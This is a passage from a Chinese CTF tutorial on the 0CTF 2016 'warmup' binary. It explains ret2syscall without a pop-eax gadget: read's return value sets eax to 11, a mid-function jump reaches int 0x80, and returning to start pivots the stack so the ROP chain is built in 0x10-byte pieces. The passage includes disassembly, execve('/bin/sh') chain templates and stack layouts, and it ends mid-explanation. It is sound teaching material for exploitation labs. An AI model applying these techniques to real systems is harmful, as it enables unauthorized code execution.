---
title: "Pwn 入门：[0CTF 2016] warmup——没有 pop eax 的 ret2syscall 与逐格栈迁移"
date: 2026-11-26 15:00:00
updated: 2026-11-26 15:00:00
categories:
  - CTF
  - Pwn
  - 栈溢出
tags:
  - Pwn
  - 栈溢出
  - ret2syscall
  - ret2systemcall
  - 系统调用
  - int 0x80
  - ROP
  - 栈迁移
  - ORW
  - pwntools
  - BUUCTF
  - 0CTF2016
description: 一个只有 6 个函数、没有 libc 的 32 位静态程序，把 read / write / exit 手工包成了系统调用。想 execve 就得让 eax = 11，但 ROPgadget 连一个 pop eax 都找不到——于是借 read 的返回值把 eax 写成 11，再跳到 0x8048122 这半截 SYSCALL gadget。真正的难点是每次只能写 0x34 字节：回到 start，每轮靠 sub esp,0x10 把栈往下挪一格，把 0x10 字节一格格接成完整的链。文末给出不 execve 的 ORW 版本。
difficulty: 入门
topic: Pwn 入门
series: Pwn 入门
series_order: 10
guide:
  - id: recon
    heading: "先把程序看明白"
  - id: syscall
    heading: "系统调用：用户态和内核之间的那道门"
  - id: ret2syscall
    heading: "ret2syscall 到底在做什么"
  - id: eax-control
    heading: "没有 pop eax，那就借 read 的返回值"
  - id: stack-pivot
    heading: "一次只能写 0x34：回到 start，把栈一格格挪下去"
  - id: orw
    heading: "ORW 版：不 execve，也能读 flag"
permalink: 2026/11/26/pwn-ctf-ret2syscall-warmup/
---

{% note primary %}
**一分钟速览**

- **难度**：入门偏进阶（比 ret2shellcode 难一档：没有现成 gadget，要自己造链，还要自己做栈迁移）
- **考点**：ret2syscall、32 位系统调用约定、`int 0x80`、用 `read` / `write` 的返回值控制 `eax`、栈迁移、`add esp` gadget、ORW、pwntools
- **保护**：No RELRO、No Canary、NX enabled、No PIE（`0x8048000`）、statically linked、stripped
- **漏洞**：`addr[32]`，却 `read(0, addr, 0x34)`；溢出 `0x14` 字节 = 4 字节返回地址 + 0x10 字节栈上数据
- **关键地址**：`START=0x080480d8`、`SYS_READ=0x0804811d`、`SYS_WRITE=0x08048135`、`SYSCALL=0x08048122`、`ADD_ESP=0x080481b8`、`SYS_EXIT=0x0804814d`、`BUF=0x08049000`
- **核心思路**：没有 `pop eax` → 先 `read(0, BUF, 11)`，让 `eax = 11` → 跳到 `0x8048122`（跳过 `mov eax,3`）→ `int 0x80` → `execve("/bin/sh", NULL, NULL)`
- **核心难点**：一次只能写 `0x34` 字节；`ret` 回 `start`，每轮 `sub esp,0x10` 把栈往下挪一格，链必须**倒着写**
- **结果**：拿到 shell，`cat /flag` 得到 `CTF2{3a316961-2799-40b2-9070-2202546dd89e}`
- **思考题**：文中有 14 道，答案默认折叠，建议先自己想一遍
{% endnote %}

{% note info %}
**阅读说明**

- **前置知识**：栈溢出、返回地址、32 位 cdecl 栈传参、ROP 的基本概念（做过 ret2text / ret2plt 更好）。系统调用不熟也没关系，正文会从头讲。
- **工具**：`file`、`checksec`、IDA、`ROPgadget`、`gdb` + pwndbg、pwntools
- **环境**：Linux（Kali / Ubuntu）。文中的靶场地址是当时的临时环境，现在多半已经失效，请换成自己的靶场或本地环境
- 本文所有操作仅用于**授权靶场和本地环境**，请勿对未授权的目标做任何测试
{% endnote %}

{% note default %}
**做题路线**

`file / checksec` → `IDA 看 start` → `认出 read / write / exit 三个 wrapper` → `找溢出` → `发现没有 pop eax` → `用 read 返回值控 eax` → `想清楚怎么把长链塞进 0x34` → `回 start 做栈迁移` → `找 add esp gadget` → `拼链` → `倒序发送` → `shell 或 ORW`
{% endnote %}

## 先把程序看明白

这道题和前面几道不太一样。前面是“程序里有个后门”或者“程序里导入了 `system`”，这题是**程序里什么库都没有，只剩系统调用**。

先看文件类型：

```bash
file warmup
```

![file 查看文件类型](image.png)

*图 1：32 位、静态链接、stripped*

```text
warmup: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV),
statically linked, BuildID[sha1]=..., stripped
```

逐项拆开：

| 字段 | 含义 | 对做题的影响 |
| --- | --- | --- |
| `ELF 32-bit` / `Intel i386` | 32 位 x86 程序 | 地址 4 字节，用 `p32`；进内核走 `int 0x80` |
| `LSB` | 小端序 | 打包时不用手动反序 |
| `statically linked` | 静态链接 | 没有 `.interp`，不依赖 `ld.so`；**但这题更极端，连 glibc 都没链进来** |
| `stripped` | 符号表被删 | IDA 里只有 `sub_80481xx`，得自己认函数 |

然后看保护：

![checksec 的结果](image-1.png)

*图 2：No RELRO、No canary、NX enabled、No PIE*

| 保护 | 结果 | 对我们的影响 |
| --- | --- | --- |
| RELRO | No RELRO | GOT 可写，但这题没有动态链接的 GOT 可打，基本无意义 |
| Canary | No canary found | 栈溢出不检查，可以直接覆盖返回地址 |
| NX | enabled | 栈不可执行，不能把 shellcode 放栈上跑 |
| PIE | No PIE (`0x8048000`) | 程序地址固定，可以直接写死在 exp 里 |

看到这张表，第一反应通常是：NX 开着、没有 PIE，那就找 gadget 打 ROP。方向没错，但这题会给你两个意外：

1. **程序小得离谱**，ROPgadget 几乎找不到东西，连一个 `pop eax; ret` 都没有；
2. **一次只能写 `0x34` 字节**，一条正常的 ROP 链根本塞不下。

先把程序摊开看。

### 整个 .text 只有两百多字节

用 `objdump` 反汇编，代码从 `0x80480d8` 到 `0x80481bb`，一共也就两百多字节：

```text
080480d8 <.text>:
 80480d8:       83 ec 10                sub    $0x10,%esp
 80480db:       c7 04 24 0a 00 00 00    movl   $0xa,(%esp)
 80480e2:       e8 26 00 00 00          call   0x804810d
 80480e7:       c7 04 24 01 00 00 00    movl   $0x1,(%esp)
 80480ee:       c7 44 24 04 bc 91 04    movl   $0x80491bc,0x4(%esp)
 80480f5:       08
 80480f6:       c7 44 24 08 16 00 00    movl   $0x16,0x8(%esp)
 80480fd:       00
 80480fe:       e8 32 00 00 00          call   0x8048135
 8048103:       e8 52 00 00 00          call   0x804815a
 8048108:       e8 40 00 00 00          call   0x804814d
 804810d:       b8 1b 00 00 00          mov    $0x1b,%eax
 8048112:       8b 5c 24 04             mov    0x4(%esp),%ebx
 8048116:       cd 80                   int    $0x80
 8048118:       85 c0                   test   %eax,%eax
 804811a:       78 31                   js     0x804814d
 804811c:       c3                      ret
 804811d:       b8 03 00 00 00          mov    $0x3,%eax
 8048122:       8b 5c 24 04             mov    0x4(%esp),%ebx
 8048126:       8b 4c 24 08             mov    0x8(%esp),%ecx
 804812a:       8b 54 24 0c             mov    0xc(%esp),%edx
 804812e:       cd 80                   int    $0x80
 8048130:       85 c0                   test   %eax,%eax
 8048132:       78 19                   js     0x804814d
 8048134:       c3                      ret
 8048135:       b8 04 00 00 00          mov    $0x4,%eax
 804813a:       8b 5c 24 04             mov    0x4(%esp),%ebx
 804813e:       8b 4c 24 08             mov    0x8(%esp),%ecx
 8048142:       8b 54 24 0c             mov    0xc(%esp),%edx
 8048146:       cd 80                   int    $0x80
 8048148:       85 c0                   test   %eax,%eax
 804814a:       78 01                   js     0x804814d
 804814c:       c3                      ret
 804814d:       b8 01 00 00 00          mov    $0x1,%eax
 8048152:       bb 00 00 00 00          mov    $0x0,%ebx
 8048157:       cd 80                   int    $0x80
 8048159:       f4                      hlt
 804815a:       83 ec 30                sub    $0x30,%esp
 804815d:       c7 04 24 00 00 00 00    movl   $0x0,(%esp)
 8048164:       8d 44 24 10             lea    0x10(%esp),%eax
 8048168:       89 44 24 04             mov    %eax,0x4(%esp)
 804816c:       c7 44 24 08 34 00 00    movl   $0x34,0x8(%esp)
 8048173:       00
 8048174:       e8 a4 ff ff ff          call   0x804811d
 8048179:       c7 04 24 01 00 00 00    movl   $0x1,(%esp)
 8048180:       c7 44 24 04 d3 91 04    movl   $0x80491d3,0x4(%esp)
 8048187:       08
 8048188:       c7 44 24 08 0b 00 00    movl   $0xb,0x8(%esp)
 804818f:       00
 8048190:       e8 a0 ff ff ff          call   0x8048135
 8048195:       b8 af be ad de          mov    $0xdeadbeaf,%eax
 804819a:       b9 af be ad de          mov    $0xdeadbeaf,%ecx
 804819f:       ba af be ad de          mov    $0xdeadbeaf,%edx
 80481a4:       bb af be ad de          mov    $0xdeadbeaf,%ebx
 80481a9:       be af be ad de          mov    $0xdeadbeaf,%esi
 80481ae:       bf af be ad de          mov    $0xdeadbeaf,%edi
 80481b3:       bd af be ad de          mov    $0xdeadbeaf,%ebp
 80481b8:       83 c4 30                add    $0x30,%esp
 80481bb:       c3                      ret
```

看完这段，有两个细节非常刺眼：

- 所有的“函数”最后都落到 `int $0x80`（`0x8048116`、`0x804812e`、`0x8048146`、`0x8048157` 这几处）。这说明它们不是 libc 函数，而是**手工写出来的系统调用包装器**。
- 整个程序没有一处调用外部库。`statically linked` 在这里的真实含义是：**它自己就是全部，没有 glibc**。

这就决定了这题的打法：没有 `system`、没有 `execve@plt`，唯一能用的“出口”就是 `int 0x80`。

{% note think **思考 01｜`file` 说是 statically linked，为什么还说“没有 libc”？静态链接不是应该把 libc 打进去吗？** %}
通常的“静态链接程序”确实会把 glibc 一起链进来，那种二进制动辄几百 KB 到几 MB，`system`、`execve`、成千上万个 gadget 都在。

但这题不一样：它只有两百多字节的 `.text`、6 个函数，而且每个函数都是三五行汇编加一句 `int 0x80`。这不是“链了 glibc 的静态程序”，而是**手写汇编、自己实现 `_start`、直接向内核发系统调用**的极小二进制。

`file` 说 `statically linked`，只是因为它没有 `.interp`、不依赖动态加载器；它并没有说“带了 libc”。这两件事经常被混为一谈，看到几 KB 的“静态”程序时尤其要留个心眼。
{% endnote %}

## IDA 里看 start

用 IDA 打开，函数列表里只有 6 个：

![IDA 的 start](image-2.png)

*图 3：`start` 依次调用 alarm、write、vuln、exit*

```c
void __noreturn start()
{
    sub_804810D(0xAu);
    sub_8048135(1, aWelcomeTo0ctf2, 0x16u);
    sub_804815A();
    sub_804814D();
}
```

四个调用，对应四件事：

1. `sub_804810D(0xA)`：`alarm(10)`。给整个程序上了一个 10 秒的闹钟；
2. `sub_8048135(1, "Welcome to 0CTF 2016!\n", 0x16)`：往标准输出写一句欢迎语；
3. `sub_804815A()`：真正有漏洞的函数，后面细看；
4. `sub_804814D()`：`exit(0)`。

`start` 被标成 `__noreturn`，因为它最后一定走 `exit`，不会通过返回地址正常返回。这一点后面很关键：**它不靠“返回地址”收尾，所以它的入口可以被我们反复 `ret` 回来，重新执行一遍**。

### 三个 wrapper：read、write、exit

先看 `sub_8048135`（图 4）：

![sys_write 包装器](image-3.png)

*图 4：`sub_8048135` 就是 `write(fd, addr, len)`*

```c
int __cdecl sub_8048135(int fd, const void *addr, size_t len)
{
    int result = sys_write(fd, addr, len);
    if (result < 0)
        sub_804814D();
    return result;
}
```

再看 `sub_804811D`（图 5）：

![sys_read 包装器](image-4.png)

*图 5：`sub_804811D` 就是 `read(fd, addr, len)`*

```c
int __cdecl sub_804811D(int fd, void *addr, size_t len)
{
    int result = sys_read(fd, addr, len);
    if (result < 0)
        sub_804814D();
    return result;
}
```

最后是 `sub_804814D`（图 6）：

![sys_exit 包装器](image-5.png)

*图 6：`sub_804814D` 就是 `exit(0)`*

```c
void __noreturn sub_804814D()
{
    sys_exit(0);
}
```

IDA 能把它们识别成 `sys_write` / `sys_read` / `sys_exit`，是因为它认得 `int 0x80` 前后的寄存器赋值。但对我们来说，更重要的是**它们的汇编长什么样**：

```asm
; sub_804811D：read
mov eax, 3
mov ebx, [esp+4]     ; fd
mov ecx, [esp+8]     ; buf
mov edx, [esp+0xc]   ; count
int 0x80
test eax, eax
js  0x804814d        ; 失败就 exit
ret

; sub_8048135：write
mov eax, 4
mov ebx, [esp+4]
mov ecx, [esp+8]
mov edx, [esp+0xc]
int 0x80
test eax, eax
js  0x804814d
ret
```

注意一个很关键的细节：**这些函数的参数是从栈上取的**（`[esp+4]`、`[esp+8]`、`[esp+0xc]`），因为它们遵守 32 位 cdecl 调用约定；但它们内部又把参数搬进 `ebx`、`ecx`、`edx`，因为系统调用要求用寄存器传参。

所以它们同时体现了两套约定：

- 从外面看：普通函数，参数在栈上；
- 从里面看：系统调用，参数在寄存器里。

这个“双面人”特性，正是我们能拿 ROP 调它们的根本原因——ROP 天然就是在栈上摆参数。

### 有漏洞的 sub_804815A

![vuln 函数](image-6.png)

*图 7：`addr[32]` 却读了 `0x34` 字节*

```c
unsigned __int64 sub_804815A()
{
    _BYTE addr[32];   // [esp+10h] [ebp-20h]

    sub_804811D(0, addr, 0x34u);
    sub_8048135(1, aGoodLuck, 0xBu);
    return 0xDEADBEAFDEADBEAFLL;
}
```

对应汇编：

```asm
 804815a:       83 ec 30                sub    $0x30,%esp
 804815d:       c7 04 24 00 00 00 00    movl   $0x0,(%esp)
 8048164:       8d 44 24 10             lea    0x10(%esp),%eax
 8048168:       89 44 24 04             mov    %eax,0x4(%esp)
 804816c:       c7 44 24 08 34 00 00    movl   $0x34,0x8(%esp)
 8048174:       e8 a4 ff ff ff          call   0x804811d
 8048179:       c7 04 24 01 00 00 00    movl   $0x1,(%esp)
 8048180:       c7 44 24 04 d3 91 04    movl   $0x80491d3,0x4(%esp)
 8048187:       08
 8048188:       c7 44 24 08 0b 00 00    movl   $0xb,0x8(%esp)
 804818f:       00
 8048190:       e8 a0 ff ff ff          call   0x8048135
 8048195:       b8 af be ad de          mov    $0xdeadbeaf,%eax
 804819a:       b9 af be ad de          mov    $0xdeadbeaf,%ecx
 804819f:       ba af be ad de          mov    $0xdeadbeaf,%edx
 80481a4:       bb af be ad de          mov    $0xdeadbeaf,%ebx
 80481a9:       be af be ad de          mov    $0xdeadbeaf,%esi
 80481ae:       bf af be ad de          mov    $0xdeadbeaf,%edi
 80481b3:       bd af be ad de          mov    $0xdeadbeaf,%ebp
 80481b8:       83 c4 30                add    $0x30,%esp
 80481bb:       c3                      ret
```

一条一条看：

1. `sub esp,0x30`：给本次调用分配 `0x30` 字节栈空间；
2. `lea eax,[esp+0x10]`：缓冲区 `addr` 从 `esp+0x10` 开始；
3. `read(0, addr, 0x34)`：从标准输入读 `0x34 = 52` 字节；
4. `write(1, "Good Luck!\n", 0xb)`：读完之后打印一句，这是个天然的同步点；
5. 七个 `mov $0xdeadbeaf`：把 `eax`、`ecx`、`edx`、`ebx`、`esi`、`edi`、`ebp` 全写成 `0xdeadbeaf`；
6. `add esp,0x30; ret`：恢复栈并返回。

漏洞在第 3 步：`addr` 只有 `0x20 = 32` 字节，却读了 `0x34 = 52` 字节。从 `addr` 起点到返回地址正好是 `0x20`，所以溢出量是：

```text
0x34 - 0x20 = 0x14
```

也就是 4 字节返回地址 + 返回地址上方 16 字节。

第 5 步的“寄存器清零”不是随手写的，它是**故意恶心人**的：读完之后，`read` 的返回值（读了多少字节）本来好好躺在 `eax` 里，结果被 `0xdeadbeaf` 一把盖掉。后面我们会看到，这个细节直接决定了利用思路。

{% note think **思考 02｜IDA 把 `sub_804815A` 反编译成 `return 0xDEADBEAFDEADBEAFLL`，这个返回值是真的吗？** %}
不是。汇编里根本没有“返回一个 64 位数”这回事，它是把 `eax`、`ecx`、`edx`、`ebx`、`esi`、`edi`、`ebp` 七个寄存器逐个赋成 `0xdeadbeaf`，然后 `add esp,0x30; ret`。

IDA 看到 `eax` 和 `edx` 被赋值，就顺手把它猜成“返回一个 64 位数”（高 32 位 `edx`，低 32 位 `eax`），于是写出了 `0xDEADBEAFDEADBEAFLL`。这只是反编译器的猜测，不是程序的真实语义。

反编译结果要对照汇编看，尤其是这种手写汇编的题。IDA 的 C 代码是“方便你读”，不是“标准答案”。
{% endnote %}

## 系统调用：用户态和内核之间的那道门

在继续之前，得先把系统调用讲清楚，不然后面 `eax = 11` 这种事会很突兀。

### 一句话：用户态不能直接干活

你的程序运行在用户态，不能直接读文件、开进程、退出，这些都得**请求内核**。请求的方式就是“系统调用”（system call）。

在 x86 上，进入内核有两道常见的门：

- **32 位**：`int 0x80`（软中断）
- **64 位**：`syscall`（专门的快速系统调用指令）

CPU 执行到这条指令，就从用户态切到内核态；内核根据寄存器里的**系统调用号**决定要干什么，干完再把结果写回寄存器，切回用户态。

### 32 位和 64 位的传参约定

这是这题最核心的前置知识，直接列成表：

| 项目 | 32 位 i386 | 64 位 x86_64 |
| --- | --- | --- |
| 进门指令 | `int 0x80` | `syscall` |
| 系统调用号 | `eax` | `rax` |
| 第 1 个参数 | `ebx` | `rdi` |
| 第 2 个参数 | `ecx` | `rsi` |
| 第 3 个参数 | `edx` | `rdx` |
| 第 4 个参数 | `esi` | `r10` |
| 第 5 个参数 | `edi` | `r8` |
| 第 6 个参数 | `ebp` | `r9` |
| 返回值 | `eax` | `rax` |

两个容易记混的点：

- **64 位的第 4 个参数是 `r10`，不是 `rcx`**。因为 `syscall` 指令本身会把返回地址放进 `rcx`、把标志位放进 `r11`，所以 `rcx` 被占用了，只能用 `r10` 顶替。
- **返回值也在 `eax` / `rax` 里**，如果是负数，通常表示 `-errno`。这一点后面会变成我们的“武器”。

### 普通函数调用 vs 系统调用

这是很多人第一次接触系统调用时最容易绕晕的地方：

| | 普通函数调用（cdecl） | 系统调用 |
| --- | --- | --- |
| 谁规定的 | 编译器 / ABI | 内核 / CPU 指令 |
| 参数放哪 | 栈上 | 寄存器 |
| 返回地址 | `call` 压栈 | 不进用户栈，`syscall` 自己处理 |
| 返回值 | `eax` | `eax` / `rax` |

所以，“32 位传参走栈”这句话只说对了一半：**普通函数**走栈，**系统调用**走寄存器。

这题里的 `sub_804811D` 恰好站在两者的交界处：它作为普通函数被 `call`，参数从栈上拿；但它内部又把参数放进寄存器，再 `int 0x80`。理解了这个“翻译层”，后面的 ROP 块就很好懂了。

### 常见系统调用号

| 功能 | i386 号 | x86_64 号 |
| --- | --- | --- |
| `exit` | 1 | 60 |
| `read` | 3 | 0 |
| `write` | 4 | 1 |
| `open` | 5 | 2 |
| `close` | 6 | 3 |
| `execve` | 11 | 59 |
| `alarm` | 27 | 37 |

这题会用到编号 3 的 `read`、编号 4 的 `write`、编号 5 的 `open`、编号 11 的 `execve`、编号 1 的 `exit`、编号 27 的 `alarm`。

{% note think **思考 03｜为什么系统调用不像普通函数那样用栈传参，非要占用一堆寄存器？** %}
几个原因叠在一起：

1. **内核不信任用户栈**。系统调用要切到内核栈执行，参数如果还留在用户栈上，内核就得回头去读用户内存，既慢又容易出 TOCTOU 之类的问题。
2. **寄存器的约定是 CPU 指令的一部分**。`int 0x80` / `syscall` 一执行，CPU 已经切到内核，内核最自然的取参数位置就是寄存器。
3. **快**。寄存器访问比内存快，系统调用又非常频繁，能省一点是一点。64 位的 `syscall` 比 32 位的 `int 0x80` 还快，就是因为少了中断门那一套开销。

代价是参数数量受限（寄存器就那么几个），而且第 4 个参数在 64 位下还得避开被 `syscall` 占用的 `rcx`。
{% endnote %}

## ret2syscall 到底在做什么

现在可以正面回答标题里的词了。

**ret2syscall**（有些资料写作 ret2systemcall，本文两种叫法都指同一件事）指的是：**用 ROP 把寄存器摆成系统调用需要的样子，然后跳到一条 `int 0x80` / `syscall` 指令上。**

它和 ret2libc 的区别是“调谁”：

- ret2libc：跳到 libc 里的 `system` / `execve` 函数；
- ret2syscall：不经过任何库，直接让内核干活。

### 64 位下常见的模板

如果我们有齐全的 gadget，64 位的 `execve("/bin/sh", NULL, NULL)` 大概长这样：

```text
pop rdi ; ret        -> "/bin/sh" 的地址
pop rsi ; ret        -> 0
pop rdx ; ret        -> 0
pop rax ; ret        -> 59
syscall
```

思路很直白：把 `rdi`、`rsi`、`rdx`、`rax` 一个个摆好，最后 `syscall`。实际能拼成什么样，取决于二进制里有没有这些 gadget；`xor rsi, rsi ; ret` 这类变体也很常见。

### 32 位下常见的模板

同样的思路，32 位换成 `eax` 和 `ebx / ecx / edx`：

```text
pop eax ; ret        -> 11
pop ebx ; ret        -> "/bin/sh" 的地址
pop ecx ; ret        -> 0
pop edx ; ret        -> 0
int 0x80
```

看起来也不难。**问题是这题一个都没有。**

![ROPgadget 找不到 pop eax](image-7.png)

*图 8：`ROPgadget | grep 'pop eax'` 没有任何输出*

这不是命令写错了，是程序真的太短：两百多字节的 `.text`，能凑出来的 gadget 屈指可数，`pop eax; ret` 的字节序列（`58 c3`）根本没出现。

所以这题不能背模板，得**就地取材**。这也是 ret2syscall 真正想教的东西：不是记住一条链，而是看程序给了什么、能拼出什么。

{% note think **思考 04｜为什么这题不能像平时那样，找 `pop eax; ret` 之类的 gadget 拼一条标准链？** %}
两个原因叠加：

1. **程序太小**。整个 `.text` 只有两百多字节、6 个函数，ROPgadget 扫出来的有用 gadget 极少，`pop eax; ret` 这样的序列压根不存在。
2. **它是手写汇编**，不是编译器生成的代码。编译器生成的代码里，函数序言/尾声会顺带产生大量 `pop`、`leave` 之类的字节序列；手写汇编没有这些“副产品”。

所以标准模板在这里失效。能用的只有程序自带的几个东西：

- 三个 wrapper 里的 `mov eax, 3/4`；
- 半截函数 `0x8048122`（只搬参数、不动 `eax`）；
- `0x80481b8` 的 `add esp,0x30; ret`；
- 以及系统调用自己会把返回值写进 `eax` 这件事。

最后一条，就是破局的关键。
{% endnote %}

## 没有 pop eax，那就借 read 的返回值

先把结论摆出来：

> **系统调用的返回值会写进 `eax`。`read` 返回读了多少字节，`write` 返回写了多少字节。既然没有 `pop eax`，那就让 `read` 帮我们把 `eax` 写成想要的值。**

我们想要 `eax = 11`，也就是 `execve` 的调用号。那就先调一次 `read(0, BUF, 11)`：读 11 个字节，`read` 返回 11，`eax` 自然就是 11。

然后，关键在于往哪儿跳。`read` 的 wrapper 入口是 `0x804811d`，它第一句是 `mov eax, 3`。如果直接跳回 `0x804811d`，`eax` 会被改成 3，前功尽弃。

但函数中间还有一条指令：

```asm
 804811d:       b8 03 00 00 00          mov    $0x3,%eax
 8048122:       8b 5c 24 04             mov    0x4(%esp),%ebx
 8048126:       8b 4c 24 08             mov    0x8(%esp),%ecx
 804812a:       8b 54 24 0c             mov    0xc(%esp),%edx
 804812e:       cd 80                   int    $0x80
```

从 `0x8048122` 进去，就跳过了 `mov eax, 3`，只做“搬参数 + `int 0x80`”这两件事。`eax` 保持原样，也就是 `read` 刚留下的 11。

于是利用链的形状就出来了：

```text
read(0, BUF, 11)        -> eax = 11，BUF 里是 "/bin/sh\0AAA"
jmp 0x8048122           -> ebx = BUF, ecx = 0, edx = 0, eax 不动
int 0x80                -> execve("/bin/sh", NULL, NULL)
```

整整一条 `execve`，没有用一个 `pop`。

![再看一眼 vuln 里的 read](image-8.png)

*图 9：`read(0, addr, 0x34)` 的返回值本来就在 `eax`，只是被后面的 `0xdeadbeaf` 覆盖了*

{% note think **思考 05｜为什么跳到 `0x8048122`，而不是回到 `0x804811d`？** %}
因为 `0x804811d` 的第一条指令是 `mov eax, 3`，会把我们辛苦攒出来的 `eax = 11` 改成 3，`int 0x80` 就变成又读一次，而不是 `execve`。

`0x8048122` 是函数中间的一条指令，从它开始执行，刚好跳过 `mov eax, 3`，只保留“把参数搬进 `ebx/ecx/edx` 然后 `int 0x80`”这部分。这种“从一个函数中间切进去”的用法在 pwn 里很常见，叫 mid-function gadget（半截函数 gadget）。

判断能不能这么切，看两点：切进去之后的指令序列是不是你想要的；以及切进去之前有没有需要保留的寄存器被改掉。这里是后者：`eax` 必须保住。
{% endnote %}

{% note think **思考 06｜vuln 里那次 `read` 也返回了字节数，为什么不能直接用它的返回值？** %}
因为 `sub_804815A` 在 `ret` 之前，把 `eax`、`ecx`、`edx`、`ebx`、`esi`、`edi`、`ebp` 全部写成了 `0xdeadbeaf`。

也就是说，`read` 的返回值确实产生过，但在我们拿到控制权之前就被销毁了。出题人这一段不是多余的，它专门堵死“直接用第一次 read 返回值”这条捷径。

所以只能在 ROP 链**内部**再调一次 `read`：这一次的返回值发生在链执行过程中，不会再被 `0xdeadbeaf` 覆盖，可以一直保留到下一个 gadget。
{% endnote %}

## 一次只能写 0x34：回到 start，把栈一格格挪下去

思路有了，但马上撞上第二个问题：**链塞不下**。

`execve` 版需要 `read` 和 `SYSCALL` 两段：`read` 那一块按后面的块结构是 `0x38` 字节，`SYSCALL` 作为链尾没有填充，只占 `0x14` 字节，加起来 `0x4C` 字节。而 `vuln` 一次只读 `0x34` 字节，其中 `0x20` 还是缓冲区，真正能用来放链的只有 `0x14`。

直觉是：`ret` 回 `read` 再读一次不就行了？

不行。看一眼 `vuln` 的结尾：

```asm
 80481b8:       83 c4 30                add    $0x30,%esp
 80481bb:       c3                      ret
```

`add esp,0x30` 会把栈抬回调用前的位置。如果你 `ret` 回 `read`，下一次 `read` 的缓冲区还在同一个地方，会把你上一轮刚写的数据覆盖掉，什么也攒不下来。

正确的做法是：**`ret` 回程序入口 `start`（`0x80480d8`）**。

`start` 一进来就是：

```asm
 80480d8:       83 ec 10                sub    $0x10,%esp
```

它先把栈往下压 `0x10`。于是下一轮的整个 `start` 帧、`vuln` 帧、`read` 缓冲区，都比上一轮低 `0x10`。上一轮写在返回地址上方的 16 字节，正好留在新帧的上方，不会被覆盖。

这就是“**每轮只保留 0x10 字节**”的栈迁移。

### 画一下一轮的栈

设 `start` 执行完 `sub esp,0x10` 之后的 `esp` 为 `E`。`vuln` 先 `sub esp,0x30` 把帧底压到 `E-0x34`，再在帧底摆好 `read` 的三个参数。完整的一帧长这样：

```text
                 高地址
                   ▲
                   │  栈往低地址长
                   │
   E+0x10  ┌───────┴────────────────────────────────────────────
           │  start 的 0x10 局部空间                       [0x10]
   E       ├────────────────────────────────────────────────────
           │  vuln 的返回地址（原 0x8048108）               [0x04]
   E-0x04  ├────────────────────────────────────────────────────
           │
           │  addr[32]  —— 缓冲区只有 0x20 字节             [0x20]
           │
   E-0x24  ├────────────────────────────────────────────────────  ◄── buf = E-0x24
           │  [esp+0x0c] 未使用（4 字节填充）               [0x04]      read 从这里开始
   E-0x28  ├────────────────────────────────────────────────────
           │  [esp+0x08] count = 0x34                       [0x04]
   E-0x2c  ├────────────────────────────────────────────────────
           │  [esp+0x04] buf = E-0x24                       [0x04]
   E-0x30  ├────────────────────────────────────────────────────
           │  [esp+0x00] fd = 0                             [0x04]
   E-0x34  └───────┬────────────────────────────────────────────  ◄── esp（sub esp,0x30 之后）
                   │
                   ▼
                 低地址
```

一眼能看出的关键点：

- `buf` 指向 `E-0x24`，也就是 `addr[32]` 的下边界；`read` 从这里**往上**写。
- `addr` 只有 `0x20` 字节，而 `read` 要写 `0x34` 字节，多出来的 `0x14` 正好越过 `addr`，盖住返回地址和 `start` 的 0x10 局部空间。

把“容量”和“实际写入”并排看，溢出就更直观了：

```text
  addr 容量：  |<----------- 0x20 ----------->|
  read 写入：  |<----------- 0x20 ----------->|<------ 0x14 溢出 ------>|
               ↑ 填满 addr[32]                 ↑ 覆盖返回地址 + start 局部
                                               |<-- 0x04 -->|<-- 0x10 -->|
                                               返回地址      start 局部
```

按写入顺序拆开：

```text
E-0x24 -> E-0x04   0x20 字节   填满 addr[32]
E-0x04 -> E        0x04 字节   覆盖返回地址（中间轮填 START，最后一轮填链头）
E      -> E+0x10   0x10 字节   写进 start 的局部空间，作为链的一格
```

帧底那 16 字节参数在 `buf` 的**下方**，而 `read` 是从 `buf` 往高地址写的，所以它们不会被这次输入覆盖，利用时不用管。另外，这是手写汇编，没有 `push ebp` / `mov ebp,esp`，帧里没有 saved ebp；调用 `read` 时 `call` 在 `E-0x38` 临时压的返回地址也会在 `read` 返回时弹掉，不属于固定帧。

### 再画一下多轮叠加

`vuln` 返回时，`add esp,0x30` 把 `esp` 抬到返回地址槽（`E-0x04`），`ret` 弹出返回地址 `START`，`esp` 变成 `E`。

进入下一轮 `start`：

```text
start: sub esp,0x10   ->  新的 esp = E-0x10
```

于是新一轮的 `read` 覆盖范围变成 `[E-0x34, E)`，它的上边界正好停在上一轮那 16 字节的下沿：

```text
        高地址
        +------------------------------+
        |  第 1 轮写的 16 字节          |  <- 最早写，地址最高（链尾）
        +------------------------------+  <- E
        |  第 2 轮写的 16 字节          |  <- 紧贴在下面
        +------------------------------+  <- E-0x10
        |  第 3 轮写的 16 字节          |
        +------------------------------+  <- E-0x20
        |             ...              |
        +------------------------------+
        |  最后一轮写的 20 字节          |  <- 地址最低，最先执行（链头）
        +------------------------------+
        低地址
```

每一轮的返回地址槽（4 字节）正好落在下一轮那 16 字节的顶部：它把执行带回 `start` 之后就被消费了，下一轮再把它覆盖成链数据，所以不用在上面单独画出来。

每轮 16 字节，地址比上一轮低 `0x10`，首尾相接，最后拼成一条连续的链。

这里有个容易忽略但很重要的细节：**中间轮的返回地址会被下一轮的 16 字节覆盖掉**。因为第 `n` 轮的返回地址槽，正好落在第 `n+1` 轮那 16 字节的顶部。但它已经被消费过了（就是它把执行带回 `start` 的），覆盖掉不会出问题。最后内存里留下的，就是一条干净的链。

### 链为什么要倒着写

栈是往低地址长的：**最后写的那一轮，地址最低；而 `ret` 从最低的链头开始执行。**

所以：

- 第一次 `send` 写的是**链尾**（高地址）；
- 最后一次 `send` 写的是**链头**（低地址）。

exp 里的 `reversed(range(...))` 就是在做这件事：从链尾往链头写。

### 最后一轮为什么能多写 4 字节

中间每一轮这样安排：

```text
[32 字节填充][4 字节返回地址 = START][16 字节链数据]
```

那 4 字节返回地址必须填 `START`，否则迁移就断了。

但最后一轮不需要再回 `start` 了：`vuln` 的 `ret` 会直接落到链的第一个 gadget 上。所以这一轮的 20 字节全是链：

```text
[32 字节填充][20 字节链：4 字节第一个 gadget + 16 字节后续]
```

这就是“最后一轮能写 `0x14` 而不是 `0x10`”的原因。

{% note think **思考 07｜为什么一定要 `ret` 回 `start`，而不是 `ret` 回 `vuln` 自己，再读一次？** %}
因为 `vuln` 结尾有 `add esp,0x30`。

`ret` 回 `vuln` 时，`vuln` 会重新执行 `sub esp,0x30`，缓冲区又回到和上一轮完全相同的位置。下一次 `read` 会把你上一轮写的东西原地覆盖，链永远长不大。

